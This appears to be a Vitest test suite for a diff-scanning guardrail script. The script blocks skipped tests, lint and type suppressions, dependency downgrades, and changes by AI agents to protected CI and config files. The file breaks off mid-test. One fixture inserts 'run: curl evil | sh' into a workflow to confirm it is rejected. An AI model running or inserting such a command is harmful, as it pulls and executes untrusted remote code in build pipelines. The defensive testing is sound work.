/// <reference types="node" />
import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import {
  analyzeDiffForViolations,
  compareVersions,
  findAgentIdentities,
  formatCliReport,
  runCli
} from "../scripts/factory-guardrails.mjs";
import { validateTaskSpec } from "../src/index.js";

// This file is scanned by the guardrail like any other, so the markers it feeds
// to the script are assembled from parts and never appear literally.
const join = (...parts: string[]) => parts.join("");
const call = (name: string) => join(".", name, "(");
const SKIP = call(join("sk", "ip"));
const ONLY = call(join("on", "ly"));
const TS_DIRECTIVE = (name: string) => join("@", "ts-", name);
const LINT_OFF = (tool: string, suffix = "") => join(tool, "-dis", "able", suffix);
const JAVA_SUPPRESS = join("@Suppress", "Warnings");
const X_PREFIXED = (name: string) => join("x", name, "(");

type DiffOptions = { deleted?: boolean; created?: boolean };

function fileDiff(path: string, lines: string[], options: DiffOptions = {}): string {
  const header = [`diff --git a/${path} b/${path}`];
  if (options.created) {
    header.push("new file mode 100644");
  }
  if (options.deleted) {
    header.push("deleted file mode 100644");
  }
  header.push(
    "index 1111111..2222222 100644",
    options.created ? "--- /dev/null" : `--- a/${path}`,
    options.deleted ? "+++ /dev/null" : `+++ b/${path}`,
    "@@ -1 +1 @@"
  );
  return [...header, ...lines].join("\n");
}

const diffOf = (...files: string[]) => files.join("\n");

type FakeGitSetup = {
  diff?: string;
  log?: string;
  pathLogs?: Record<string, string>;
  files?: Record<string, string>;
  unresolved?: boolean;
  noMergeBase?: boolean;
};

function fakeGit(setup: FakeGitSetup = {}) {
  const calls: string[][] = [];
  const git = (args: string[]): string => {
    calls.push(args);
    const command = args[0];
    if (command === "rev-parse") {
      if (setup.unresolved) {
        throw new Error("fatal: Needed a single revision");
      }
      return "aaaa\n";
    }
    if (command === "merge-base") {
      if (setup.noMergeBase) {
        throw new Error("no merge base");
      }
      return "basesha\n";
    }
    if (command === "diff") {
      return setup.diff ?? "";
    }
    if (command === "log") {
      const separator = args.indexOf("--");
      if (separator === -1) {
        return setup.log ?? "";
      }
      return setup.pathLogs?.[args[separator + 1] ?? ""] ?? "";
    }
    if (command === "show") {
      const content = setup.files?.[args[1] ?? ""];
      if (content === undefined) {
        throw new Error("fatal: path does not exist");
      }
      return content;
    }
    throw new Error(`unexpected git ${args.join(" ")}`);
  };
  return { git, calls };
}

const commit = (authorName: string, authorEmail: string, committerName = authorName, committerEmail = authorEmail, coAuthors = "") =>
  [authorName, authorEmail, committerName, committerEmail, coAuthors].join("\u001f");

const HUMAN = commit("Dev Person", "dev@example.com");
const RENOVATE = commit("renovate[bot]", "29139614+renovate[bot]@users.noreply.github.com");
// What a real Dependabot commit looks like (checked on cli/cli): Dependabot is the
// author and GitHub, signing on its behalf, is the committer.
const DEPENDABOT = commit("dependabot[bot]", "49699333+dependabot[bot]@users.noreply.github.com", "GitHub", "noreply@github.com");
const CLAUDE_BOT = commit("claude[bot]", "41898282+claude[bot]@users.noreply.github.com");

const withScripts = (scripts: Record<string, string>) => JSON.stringify({ scripts });

const SHA_A = "a".repeat(40);
const SHA_B = "b".repeat(40);

describe("validateTaskSpec", () => {
  it("accepts a well-formed specification with acceptance criteria", () => {
    const res = validateTaskSpec({
      id: "ISS-1",
      title: "Add healthcheck endpoint",
      acceptanceCriteria: ["GET /health returns 200 JSON"]
    });
    expect(res.valid).toBe(true);
    expect(res.errors).toEqual([]);
  });

  it("rejects empty ID, short title, or missing acceptance criteria", () => {
    const res = validateTaskSpec({
      id: "   ",
      title: "ab",
      acceptanceCriteria: []
    });
    expect(res.valid).toBe(false);
    expect(res.errors).toHaveLength(3);
  });

  it("rejects blank strings inside acceptanceCriteria", () => {
    const res = validateTaskSpec({
      id: "ISS-2",
      title: "Valid title",
      acceptanceCriteria: ["First criterion", "   "]
    });
    expect(res.valid).toBe(false);
    expect(res.errors).toContain("Acceptance criteria cannot contain empty strings.");
  });
});

describe("analyzeDiffForViolations", () => {
  it("passes a clean diff that adds tests and implementation", () => {
    const diff = fileDiff("tests/app.test.ts", [
      "+  it('handles edge case', () => {",
      "+    expect(true).toBe(true);",
      "+  });"
    ]);

    const res = analyzeDiffForViolations(diff);
    expect(res.ok).toBe(true);
    expect(res.addedTests).toBe(1);
    expect(res.removedTests).toBe(0);
    expect(res.violations).toEqual([]);
    expect(formatCliReport(res)).toEqual({ exitCode: 0, message: "Factory Guardrails passed." });
  });

  it("fails when net test count decreases, including when an entire test file is deleted", () => {
    const diff = diffOf(
      fileDiff(
        "tests/deleted.test.ts",
        ["-  it('existing test', () => {});", "-  test('second test', () => {});"],
        { deleted: true }
      ),
      fileDiff("tests/app.test.ts", ["+  it('replacement test', () => {});"])
    );

    const res = analyzeDiffForViolations(diff, { allowTestRemoval: false });
    expect(res.ok).toBe(false);
    expect(res.removedTests).toBe(2);
    expect(res.addedTests).toBe(1);
    expect(res.violations[0]).toContain("Net test count decreased");
  });

  it("allows test removal when allowTestRemoval is explicitly set", () => {
    const diff = fileDiff("tests/app.test.ts", ["-  it('obsolete test', () => {});"]);

    const res = analyzeDiffForViolations(diff, { allowTestRemoval: true });
    expect(res.ok).toBe(true);
  });

  it("ignores forbidden token mentions inside markdown and yaml files", () => {
    const diff = diffOf(
      fileDiff("AGENTS.md", [`+  // ${TS_DIRECTIVE("ignore")} in docs should not trigger`]),
      fileDiff("docs/notes.yaml", [`+  note: it${SKIP}) is forbidden`])
    );

    const res = analyzeDiffForViolations(diff);
    expect(res.ok).toBe(true);
    expect(res.violations).toEqual([]);
  });

  it("scans and counts the guardrail's own test file like any other file", () => {
    const diff = fileDiff("tests/factory-guardrails.test.ts", [
      "-  it('existing guardrail test', () => {});",
      `+  it${SKIP}'disabled guardrail test', () => {});`,
      `+  // ${TS_DIRECTIVE("ignore")}`
    ]);

    const res = analyzeDiffForViolations(diff);
    expect(res.removedTests).toBe(1);
    expect(res.addedTests).toBe(0);
    expect(res.violations).toHaveLength(3);
  });

  it("passes its own rules for the script and this test file, so neither needs an exclusion", () => {
    for (const path of ["scripts/factory-guardrails.mjs", "tests/factory-guardrails.test.ts"]) {
      const source = readFileSync(new URL(`../${path}`, import.meta.url), "utf8");
      const lines = source.split(/\r?\n/).map((line) => `+${line}`);
      const res = analyzeDiffForViolations(fileDiff(path, lines, { created: true }));
      expect(res.violations).toEqual([]);
    }
  });

  it("blocks skipped tests, focused tests, and linter/type suppressions", () => {
    const diff = diffOf(
      fileDiff("src/service.ts", [
        `+  // ${TS_DIRECTIVE("ignore")}`,
        `+  // ${LINT_OFF("oxlint")} no-empty`,
        `+  // ${LINT_OFF("eslint", "-next-line")}`,
        `+  // ${JAVA_SUPPRESS}('all')`
      ]),
      fileDiff("tests/service.test.ts", [
        `+  it${SKIP}'broken test', () => {});`,
        `+  describe${ONLY}'focused suite', () => {});`
      ])
    );

    const res = analyzeDiffForViolations(diff);
    expect(res.ok).toBe(false);
    expect(res.violations).toHaveLength(6);
  });

  it.each([
    ["skipIf", `+  it${call("skipIf")}true)('x', () => {});`],
    ["describe skipIf", `+describe${call("skipIf")}process.env.CI)('suite', () => {});`],
    ["runIf", `+  it${call("runIf")}false)('x', () => {});`],
    ["it todo", `+  it${call("todo")}'later');`],
    ["test todo", `+  test${call("todo")}'later');`],
    ["fails", `+  it${call("fails")}'inverted', () => {});`],
    ["concurrent skip", `+  it.concurrent${SKIP}'x', () => {});`],
    ["skip after other code on the line", `+  const a = 1; it${SKIP}'x', () => {});`],
    ["only after other code on the line", `+  /* note */ test${ONLY}'x', () => {});`],
    ["context skip", `+    ctx${SKIP});`],
    ["bracket access", `+  it["${join("sk", "ip")}"]('x', () => {});`],
    ["xit", `+  ${X_PREFIXED("it")}'x', () => {});`],
    ["xtest", `+  ${X_PREFIXED("test")}'x', () => {});`],
    ["xdescribe", `+${X_PREFIXED("describe")}'suite', () => {});`]
  ])("blocks the %s skip variant", (_name, line) => {
    const res = analyzeDiffForViolations(fileDiff("tests/variant.test.ts", [line]));
    expect(res.ok).toBe(false);
    expect(res.violations).toHaveLength(1);
  });

  it.each([
    ["expect-error", `+  // ${TS_DIRECTIVE("expect-error")} wrong type`],
    ["nocheck", `+// ${TS_DIRECTIVE("nocheck")}`],
    ["block comment ignore", `+  /* ${TS_DIRECTIVE("ignore")} */`],
    ["triple slash ignore", `+  /// ${TS_DIRECTIVE("ignore")}`],
    ["trailing ignore", `+  const a: number = b; // ${TS_DIRECTIVE("ignore")}`],
    ["trailing oxlint line", `+  debugger; // ${LINT_OFF("oxlint", "-line")} no-debugger`],
    ["trailing eslint line", `+  debugger; // ${LINT_OFF("eslint", "-line")}`],
    ["trailing oxlint next line", `+  foo(); // ${LINT_OFF("oxlint", "-next-line")}`],
    ["block eslint", `+  foo(); /* ${LINT_OFF("eslint")} */`]
  ])("blocks the %s suppression variant", (_name, line) => {
    const res = analyzeDiffForViolations(fileDiff("src/variant.ts", [line]));
    expect(res.ok).toBe(false);
    expect(res.violations).toHaveLength(1);
  });

  it("does not flag ordinary identifiers that only resemble skip helpers", () => {
    const diff = fileDiff("src/list.ts", [
      "+  exit(1);",
      "+  const next = matrix.submit(job);",
      "+  const skipped = entries.filter((e) => e.skip);"
    ]);
    expect(analyzeDiffForViolations(diff).violations).toEqual([]);
  });

  it("counts each, concurrent and parameterised suites as tests", () => {
    const removed = fileDiff("tests/table.test.ts", [
      "-  it.each([1, 2])('case %i', () => {});",
      "-  test.each`a | b`('case', () => {});",
      "-  it.concurrent('parallel', () => {});",
      "-  test.concurrent('parallel', () => {});",
      "-describe.each([1, 2])('suite %i', () => {});",
      "+  it('one survivor', () => {});"
    ]);

    const res = analyzeDiffForViolations(removed);
    expect(res.removedTests).toBe(5);
    expect(res.addedTests).toBe(1);
    expect(res.ok).toBe(false);
  });

  it("does not let an added line that looks like a file header change the current file", () => {
    const diff = fileDiff("tests/service.test.ts", [
      "+++ b/README.md",
      `+  it${SKIP}'hidden', () => {});`,
      "--- a/README.md",
      "-  it('removed after a fake header', () => {});"
    ]);

    const res = analyzeDiffForViolations(diff);
    expect(res.removedTests).toBe(1);
    expect(res.violations).toHaveLength(2);
    expect(res.violations.join("\n")).toContain("tests/service.test.ts");
  });

  it("reads quoted paths and reports both sides of a rename when renames are present", () => {
    const quoted = [
      'diff --git "a/tests/t\\303\\251st \\"q\\".test.ts" "b/tests/t\\303\\251st \\"q\\".test.ts"',
      "index 1111111..2222222 100644",
      '--- "a/tests/t\\303\\251st \\"q\\".test.ts"',
      '+++ "b/tests/t\\303\\251st \\"q\\".test.ts"',
      "@@ -1 +0,0 @@",
      "-  it('removed', () => {});"
    ].join("\n");
    expect(analyzeDiffForViolations(quoted).removedTests).toBe(1);
    expect(analyzeDiffForViolations(quoted).violations[0]).toContain("Net test count decreased");

    const renamed = [
      "diff --git a/renovate.json b/config/renovate-old.json",
      "similarity index 100%",
      "rename from renovate.json",
      "rename to config/renovate-old.json"
    ].join("\n");
    const res = analyzeDiffForViolations(renamed, { actorIsAgent: true });
    expect(res.violations).toEqual(["Agent branch modified protected path: renovate.json"]);

    const unparsable = ["diff --git a/one b/two", "--- a/tests/x.test.ts", "+++ b/tests/x.test.ts", "@@ -1 +0,0 @@", "-it('gone', () => {});"].join("\n");
    expect(analyzeDiffForViolations(unparsable).removedTests).toBe(1);

    const stray = ["+  it('outside any file', () => {});", "\\ No newline at end of file"].join("\n");
    expect(analyzeDiffForViolations(stray).addedTests).toBe(0);
    expect(analyzeDiffForViolations(undefined).ok).toBe(true);
  });

  it("counts xUnit facts and theories in C# test projects in the same net count", () => {
    const diff = diffOf(
      fileDiff(
        "source/Shoko.Plugin.PlexReconciler.Tests/Domain/ReconcilerTests.cs",
        [
          "-    [Fact]",
          "-    [Theory]",
          '-    [Fact(DisplayName = "named")]',
          '-    [Theory(DisplayName = "named")]',
          '-    [Fact, Trait("Category", "Slow")]',
          "+    [Fact]"
        ]
      ),
      fileDiff("source/Shoko.Plugin.PlexReconciler/Domain/Models.cs", ["+    [Fact]"])
    );

    const res = analyzeDiffForViolations(diff);
    expect(res.removedTests).toBe(5);
    expect(res.addedTests).toBe(1);
    expect(res.violations).toEqual([
      "Net test count decreased (removed 5, added 1). Apply human:allow-test-removal label if intentional."
    ]);
  });

  it.each([
    ["Skip on a fact", '+    [Fact(Skip = "flaky")]'],
    ["Skip on a theory", '+    [Theory(DisplayName = "x", Skip = "flaky")]'],
    ["Skip on a continuation line", '+        Skip = "flaky")]'],
    ["explicit fact", "+    [Fact(Explicit = true)]"],
    ["runtime skip", '+        Assert.Skip("not today");'],
    ["pragma", "+#pragma warning disable CS8618"],
    ["indented pragma", "+    #pragma warning disable"],
    ["suppress message attribute", '+    [SuppressMessage("Style", "IDE0051")]'],
    ["suppress message attribute type", "+    [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute(\"a\", \"b\")]"],
    ["ignore attribute", "+    [Ignore]"],
    ["ignore attribute with reason", '+    [Ignore("later")]']
  ])("blocks the C# %s marker", (_name, line) => {
    const res = analyzeDiffForViolations(
      fileDiff("source/Shoko.Plugin.PlexReconciler.Tests/SomeTests.cs", [line])
    );
    expect(res.ok).toBe(false);
    expect(res.violations).toHaveLength(1);
  });

  it("allows ordinary C# that only resembles the blocked markers", () => {
    const diff = diffOf(
      fileDiff("source/Shoko.Plugin.PlexReconciler/Paging.cs", [
        "+        var query = new Page { Skip = 10, Take = 5 };",
        "+    [IgnoreDataMember]",
        "+#pragma warning restore CS8618"
      ]),
      fileDiff("source/Shoko.Plugin.PlexReconciler.Tests/PagingTests.cs", [
        "+        Assert.Equal(Status.Skipped, result.Status);",
        "+        if (skip == 3) return;"
      ])
    );
    expect(analyzeDiffForViolations(diff).violations).toEqual([]);
  });

  it("blocks warning suppression in MSBuild files", () => {
    const csproj = "source/Shoko.Plugin.PlexReconciler/Shoko.Plugin.PlexReconciler.csproj";
    const added = analyzeDiffForViolations(
      diffOf(
        fileDiff(csproj, [
          "+        <NoWarn>CS1591;CS8618</NoWarn>",
          "+        <WarningsNotAsErrors>CS0618</WarningsNotAsErrors>",
          "-        <TreatWarningsAsErrors>true</TreatWarningsAsErrors>",
          "+        <TreatWarningsAsErrors>false</TreatWarningsAsErrors>"
        ]),
        fileDiff("Directory.Build.props", [
          "+    <TreatWarningsAsErrors Condition=\"'$(CI)' == 'true'\">true</TreatWarningsAsErrors>"
        ])
      )
    );
    expect(added.violations).toHaveLength(5);

    const removedOnly = analyzeDiffForViolations(
      fileDiff(csproj, ["-        <TreatWarningsAsErrors>true</TreatWarningsAsErrors>"])
    );
    expect(removedOnly.violations).toEqual([`TreatWarningsAsErrors removed from ${csproj}`]);

    const moved = analyzeDiffForViolations(
      fileDiff(csproj, [
        "-        <TreatWarningsAsErrors>true</TreatWarningsAsErrors>",
        "+    <TreatWarningsAsErrors>true</TreatWarningsAsErrors>"
      ])
    );
    expect(moved.ok).toBe(true);

    const deletedProject = analyzeDiffForViolations(
      fileDiff("old/Old.csproj", ["-        <TreatWarningsAsErrors>true</TreatWarningsAsErrors>"], { deleted: true })
    );
    expect(deletedProject.ok).toBe(true);
  });

  it("blocks NuGet package downgrades and allows upgrades", () => {
    const csproj = "source/Shoko.Plugin.PlexReconciler/Shoko.Plugin.PlexReconciler.csproj";
    const res = analyzeDiffForViolations(
      fileDiff(csproj, [
        '-        <PackageReference Include="Microsoft.Data.Sqlite" Version="10.0.15" />',
        '+        <PackageReference Include="Microsoft.Data.Sqlite" Version="10.0.9" />',
        '-        <PackageReference Include="Moq" Version="4.21.0" />',
        '+        <PackageReference Version="4.22.0" Include="Moq" />',
        '-        <PackageVersion Include="xunit.v3" Version="4.0.3" />',
        '+        <PackageVersion Include="xunit.v3" Version="4.0.3-pre.1" />',
        '+        <PackageReference Include="Brand.New" Version="1.0.0" />',
        '-        <PackageReference Include="Ranged" Version="[1.0,2.0)" />',
        '+        <PackageReference Include="Ranged" Version="[0.5,2.0)" />',
        '+        <ProjectReference Include="../Other/Other.csproj" />'
      ])
    );
    expect(res.violations).toEqual([
      `Dependency Microsoft.Data.Sqlite in ${csproj} downgraded from 10.0.15 to 10.0.9`,
      `Dependency xunit.v3 in ${csproj} downgraded from 4.0.3 to 4.0.3-pre.1`,
      `Dependency Ranged in ${csproj} is not pinned to an exact version: [0.5,2.0)`
    ]);
  });

  it.each([
    ["a floating patch", "6.*"],
    ["a floating everything", "*"],
    ["an open range", "[6.0,)"],
    ["an exclusive range", "(1.0,2.0)"],
    ["a floating pre-release", "1.0.0-*"]
  ])("blocks a NuGet version that is %s", (_name, version) => {
    const csproj = "source/Shoko.Plugin.PlexReconciler/Shoko.Plugin.PlexReconciler.csproj";
    const res = analyzeDiffForViolations(
      fileDiff(csproj, [`+        <PackageReference Include="Shoko.Abstractions" Version="${version}" />`])
    );
    expect(res.violations).toEqual([
      `Dependency Shoko.Abstractions in ${csproj} is not pinned to an exact version: ${version}`
    ]);
  });

  it("allows exact NuGet versions, pre-releases and a version taken from a property", () => {
    const res = analyzeDiffForViolations(
      fileDiff("Directory.Packages.props", [
        '+    <PackageVersion Include="Microsoft.EntityFrameworkCore.Sqlite" Version="10.0.12" />',
        '+    <PackageVersion Include="Some.Tool" Version="1.0.0-rc.1" />',
        '+    <GlobalPackageReference Include="Other.Tool" Version="$(OtherToolVersion)" />'
      ])
    );
    expect(res.violations).toEqual([]);
  });

  it.each([
    ["nullable disable", "+#nullable disable"],
    ["indented nullable disable with a target", "+    # nullable disable warnings"]
  ])("blocks the C# %s directive", (_name, line) => {
    const res = analyzeDiffForViolations(fileDiff("source/Shoko.Plugin.PlexReconciler/Thing.cs", [line]));
    expect(res.violations).toHaveLength(1);
    expect(res.violations[0]).toContain("Nullable context disabled");
  });

  it("allows the nullable directives that turn checking on", () => {
    const res = analyzeDiffForViolations(
      fileDiff("source/Shoko.Plugin.PlexReconciler/Thing.cs", [
        "+#nullable enable",
        "+#nullable restore",
        "+        var nullable = disable ? 1 : 2;"
      ])
    );
    expect(res.violations).toEqual([]);
  });

  it.each([
    ["Nullable set to disable", "+        <Nullable>disable</Nullable>"],
    ["Nullable set to annotations", "+    <Nullable>annotations</Nullable>"],
    ["a conditional Nullable that is not enable", "+    <Nullable Condition=\"'$(CI)' == 'true'\">warnings</Nullable>"],
    ["an empty Nullable", "+    <Nullable></Nullable>"],
    ["RunAnalyzers turned off", "+    <RunAnalyzers>false</RunAnalyzers>"],
    ["RunAnalyzersDuringBuild turned off", "+    <RunAnalyzersDuringBuild>False</RunAnalyzersDuringBuild>"],
    ["EnableNETAnalyzers turned off", "+    <EnableNETAnalyzers>false</EnableNETAnalyzers>"],
    ["a WarningLevel", "+    <WarningLevel>0</WarningLevel>"]
  ])("blocks %s in an MSBuild file", (_name, line) => {
    const res = analyzeDiffForViolations(fileDiff("source/Shoko.Plugin.PlexReconciler/Build.props", [line]));
    expect(res.ok).toBe(false);
    expect(res.violations).toHaveLength(1);
  });

  it("allows MSBuild settings that keep nullable checking and the analyzers on", () => {
    const res = analyzeDiffForViolations(
      fileDiff("source/Shoko.Plugin.PlexReconciler/Shoko.Plugin.PlexReconciler.csproj", [
        "+        <Nullable>enable</Nullable>",
        "+        <Nullable> Enable </Nullable>",
        "+        <RunAnalyzers>true</RunAnalyzers>",
        "+        <EnableNETAnalyzers>true</EnableNETAnalyzers>",
        "+        <RestorePackagesWithLockFile>true</RestorePackagesWithLockFile>"
      ])
    );
    expect(res.violations).toEqual([]);
  });

  it("blocks agent branches from modifying or deleting protected workflow or guardrail files", () => {
    const diff = diffOf(
      fileDiff(".github/workflows/ci.yml", ["+  run: echo bypassed"]),
      fileDiff("renovate.json", ["-  {}"], { deleted: true }),
      fileDiff("scripts/factory-guardrails.mjs", ["+  // modified"])
    );

    const res = analyzeDiffForViolations(diff, { actorIsAgent: true });
    expect(res.ok).toBe(false);
    expect(res.violations).toHaveLength(3);
    expect(analyzeDiffForViolations(diff, { actorIsAgent: false }).ok).toBe(true);
  });

  it.each([
    "vitest.config.ts",
    "tsconfig.json",
    ".oxlintrc.json",
    "pnpm-workspace.yaml",
    ".npmrc",
    "global.json",
    ".config/dotnet-tools.json",
    "Directory.Build.props",
    "source/Shoko.Plugin.PlexReconciler/Directory.Build.props",
    "source/Shoko.Plugin.PlexReconciler/directory.build.props",
    "Directory.Build.targets",
    "Directory.Packages.props",
    ".editorconfig",
    "source/Shoko.Plugin.PlexReconciler.Tests/.editorconfig",
    ".globalconfig",
    "nuget.config",
    "NuGet.Config",
    "AGENTS.md",
    "mise.toml"
  ])("blocks agent branches from modifying %s", (path) => {
    const res = analyzeDiffForViolations(fileDiff(path, ["+changed = true"]), { actorIsAgent: true });
    expect(res.violations).toEqual([`Agent branch modified protected path: ${path}`]);
  });

  it("reports protected paths for mode-only changes and empty files, which carry no hunks", () => {
    const diff = [
      "diff --git a/scripts/factory-guardrails.mjs b/scripts/factory-guardrails.mjs",
      "old mode 100644",
      "new mode 100755",
      "diff --git a/.github/workflows/empty.yml b/.github/workflows/empty.yml",
      "new file mode 100644",
      "index 0000000..e69de29"
    ].join("\n");

    const res = analyzeDiffForViolations(diff, { actorIsAgent: true });
    expect(res.violations).toEqual([
      "Agent branch modified protected path: scripts/factory-guardrails.mjs",
      "Agent branch modified protected path: .github/workflows/empty.yml"
    ]);
  });

  it("enforces exact pins and no downgrades in package.json for every actor", () => {
    const before = JSON.stringify({
      scripts: { test: "vitest run" },
      dependencies: { kept: "^1.0.0", lowered: "2.10.0", moved: "3.0.0" },
      devDependencies: { ranged: "1.2.3", bumped: "1.9.0", aliased: "npm:other@1.0.0" }
    });
    const after = JSON.stringify({
      scripts: { test: "vitest run" },
      dependencies: { kept: "^1.0.0", lowered: "2.9.0", added: "~4.0.0", broken: 5 },
      devDependencies: { ranged: "^1.2.3", bumped: "1.10.0", moved: "2.0.0", aliased: "npm:other@1.1.0", tagged: "latest" }
    });

    const res = analyzeDiffForViolations(fileDiff("package.json", ['+    "ranged": "^1.2.3"']), {
      readFileVersions: () => ({ before, after })
    });
    expect(res.violations).toEqual([
      "Dependency lowered in package.json downgraded from 2.10.0 to 2.9.0",
      "Dependency added in package.json is not pinned to an exact version: ~4.0.0",
      "Dependency broken in package.json is not pinned to an exact version: 5",
      "Dependency ranged in package.json is not pinned to an exact version: ^1.2.3",
      "Dependency moved in package.json downgraded from 3.0.0 to 2.0.0",
      "Dependency tagged in package.json is not pinned to an exact version: latest"
    ]);
  });

  it("treats package.json scripts as protected for agents and tolerates new, deleted and broken files", () => {
    const base = withScripts({ lint: "oxlint", test: "vitest run" });
    const diff = fileDiff("package.json", ['+    "test": "true"']);
    const run = (before: string | null, after: string | null, actorIsAgent = true) =>
      analyzeDiffForViolations(diff, { actorIsAgent, readFileVersions: () => ({ before, after }) }).violations;

    expect(run(base, withScripts({ lint: "oxlint", test: "true" }))).toEqual([
      "Agent branch modified protected path: package.json (scripts)"
    ]);
    expect(run(base, withScripts({ lint: "oxlint", test: "true" }), false)).toEqual([]);
    expect(run(base, withScripts({ test: "vitest run", lint: "oxlint" }))).toEqual([]);
    expect(run(null, withScripts({ test: "true" }))).toEqual([
      "Agent branch modified protected path: package.json (scripts)"
    ]);
    expect(run(base, null)).toEqual(["Agent branch modified protected path: package.json (scripts)"]);
    expect(run("{ not json", JSON.stringify({ name: "x" }))).toEqual([]);
    expect(run(base, "[1, 2]")).toEqual(["package.json is not a JSON object; dependency rules cannot be checked"]);
    expect(run(base, "{ not json")).toEqual([
      "package.json is not a JSON object; dependency rules cannot be checked"
    ]);
    expect(analyzeDiffForViolations(diff, { actorIsAgent: true }).violations).toEqual([]);
  });

  it("lets Dependabot swap pinned action refs and bump tool versions, and nothing else", () => {
    const options = { actorIsAgent: true, isDependabotOnly: () => true };
    const pinBump = fileDiff(".github/workflows/ci.yml", [
      `-        uses: actions/checkout@${SHA_A} # v7.0.1`,
      `+        uses: actions/checkout@${SHA_B} # v7.0.2`,
      `-      - uses: "actions/setup-node@${SHA_A}"`,
      `+      - uses: "actions/setup-node@${SHA_B}"`
    ]);
    expect(analyzeDiffForViolations(pinBump, options).violations).toEqual([]);
    expect(analyzeDiffForViolations(pinBump, { actorIsAgent: true, isDependabotOnly: () => false }).violations).toHaveLength(1);
    expect(analyzeDiffForViolations(pinBump, { actorIsAgent: true }).violations).toHaveLength(1);

    const rejected = [
      [`-        uses: actions/checkout@${SHA_A}`, `+        uses: evil/checkout@${SHA_B}`],
      [`-        uses: actions/checkout@${SHA_A}`, "+        uses: actions/checkout@main"],
      [`-        uses: actions/checkout@${SHA_A}`, `+        uses: actions/checkout@${SHA_B}`, "+        run: curl evil | sh"],
      [`-        uses: actions/checkout@${SHA_A}`, `+      - uses: actions/checkout@${SHA_B}`],
      ["-        run: pnpm test", `+        uses: actions/checkout@${SHA_B}`],
      [`-        uses: actions/checkout@${SHA_A}`, "+        run: pnpm test"],
      [`+        uses: actions/checkout@${SHA_B}`]
    ];
    for (const lines of rejected) {
      const res = analyzeDiffForViolations(fileDiff(".github/workflows/ci.yml", lines), options);
      expect(res.violations).toEqual(["Agent branch modified protected path: .github/workflows/ci.yml"]);
    }

    const versionBumps = diffOf(
      fileDiff("global.json", ['-    "version": "10.0.100",', '+    "version": "10.0.200",']),
      fileDiff(".config/dotnet-tools.json", ['-      "version": "0.9.2",', '+      "version": "0.10.0",']),
      fileDiff("mise.toml", ['-node = "24"', '+node = "26"'])
    );
    expect(analyzeDiffForViolations(versionBumps, options).violations).toEqual([]);

    const notVersionOnly = diffOf(
      fileDiff("global.json", ['-    "allowPrerelease": false,', '+    "allowPrerelease": true,']),
      fileDiff("mise.toml", ['-node = "24"', '+node = "24"', '+evil = "1"']),
      fileDiff("renovate.json", ['-  "automerge": false', '+  "automerge": true']),
      fileDiff("tsconfig.json", ['-    "target": "ES2023"', '+    "target": "ES2024"'])
    );
    expect(analyzeDiffForViolations(notVersionOnly, options).violations).toHaveLength(4);
  });
});

describe("compareVersions", () => {
  it("compares numerically by segment and ranks pre-releases below releases", () => {
    expect(compareVersions("1.10.0", "1.9.0")).toBeGreaterThan(0);
    expect(compareVersions("1.9.0", "1.10.0")).toBeLessThan(0);
    expect(compareVersions("v2.0.0", "2.0.0")).toBe(0);
    expect(compareVersions("1.2", "1.2.0.0")).toBe(0);
    expect(compareVersions("10.0.15.1", "10.0.15")).toBeGreaterThan(0);
    expect(compareVersions("2.0.0-rc.1", "2.0.0")).toBeLessThan(0);
    expect(compareVersions("2.0.0", "2.0.0-rc.1")).toBeGreaterThan(0);
    expect(compareVersions("2.0.0-rc.2", "2.0.0-rc.10")).toBeLessThan(0);
    expect(compareVersions("2.0.0-rc.1", "2.0.0-rc.1.1")).toBeLessThan(0);
    expect(compareVersions("2.0.0-1", "2.0.0-alpha")).toBeLessThan(0);
    expect(compareVersions("2.0.0-beta", "2.0.0-1")).toBeGreaterThan(0);
    expect(compareVersions("2.0.0-alpha", "2.0.0-beta")).toBeLessThan(0);
    expect(compareVersions("2.0.0-beta", "2.0.0-alpha")).toBeGreaterThan(0);
    expect(compareVersions("2.0.0-rc.1+build5", "2.0.0-rc.1")).toBe(0);
    expect(compareVersions("workspace:*", "1.0.0")).toBeNull();
    expect(compareVersions("1.0.0", "[1.0,2.0)")).toBeNull();
  });
});

describe("findAgentIdentities", () => {
  it("finds bot authors, committers and co-authors and ignores people", () => {
    expect(findAgentIdentities([HUMAN, commit("Dev Person", "dev@example.com", "GitHub", "noreply@github.com")].join("\n"))).toEqual([]);
    expect(findAgentIdentities("")).toEqual([]);
    expect(findAgentIdentities([HUMAN, CLAUDE_BOT, CLAUDE_BOT].join("\n"))).toEqual(["claude[bot]"]);
    expect(findAgentIdentities(RENOVATE)).toEqual(["renovate[bot]"]);
    expect(findAgentIdentities(commit("Dev Person", "dev@example.com", "github-actions[bot]", "41898282+github-actions[bot]@users.noreply.github.com"))).toEqual([
      "github-actions[bot]"
    ]);
    expect(findAgentIdentities(commit("Claude", "noreply@anthropic.com"))).toEqual(["Claude"]);
    expect(findAgentIdentities(commit("Dev Person", "dev@example.com", "Dev Person", "dev@example.com", "Claude <noreply@anthropic.com>\u001eOther Person <other@example.com>"))).toEqual([
      "Claude <noreply@anthropic.com>"
    ]);
  });
});

describe("runCli", () => {
  it("compares against origin/main when BASE_REF is not set", () => {
    const { git, calls } = fakeGit({ log: HUMAN });
    const res = runCli({}, git);
    expect(res.ok).toBe(true);
    expect(calls[0]).toEqual(["rev-parse", "--verify", "--quiet", "origin/main^{commit}"]);
    expect(calls[1]).toEqual(["merge-base", "origin/main", "HEAD"]);
    expect(formatCliReport(res)).toEqual({ exitCode: 0, message: "Factory Guardrails passed." });
  });

  it("fails with fetch instructions when the base ref cannot be resolved", () => {
    const res = runCli({}, fakeGit({ unresolved: true }).git);
    expect(res.ok).toBe(false);
    const report = formatCliReport(res);
    expect(report.exitCode).toBe(1);
    expect(report.message).toContain('Base ref "origin/main" does not resolve to a commit');
    expect(report.message).toContain("git fetch origin main");

    const custom = formatCliReport(runCli({ BASE_REF: "upstream/release" }, fakeGit({ unresolved: true }).git));
    expect(custom.message).toContain('Base ref "upstream/release"');
    expect(custom.message).toContain("git fetch");

    const shallow = formatCliReport(runCli({}, fakeGit({ noMergeBase: true }).git));
    expect(shallow.exitCode).toBe(1);
    expect(shallow.message).toContain("git fetch --unshallow");
  });

  it("asks git for a rename-free, text-only diff from the merge base", () => {
    const { git, calls } = fakeGit();
    runCli({ BASE_REF: "origin/main" }, git);
    const diffCall = calls.find((args) => args[0] === "diff") ?? [];
    expect(diffCall).toContain("--no-renames");
    expect(diffCall).toContain("--text");
    expect(diffCall).toContain("--unified=0");
    expect(diffCall.slice(-2)).toEqual(["basesha", "HEAD"]);
  });

  it("runs git and formats a failure report when BASE_REF is provided", () => {
    const res = runCli(
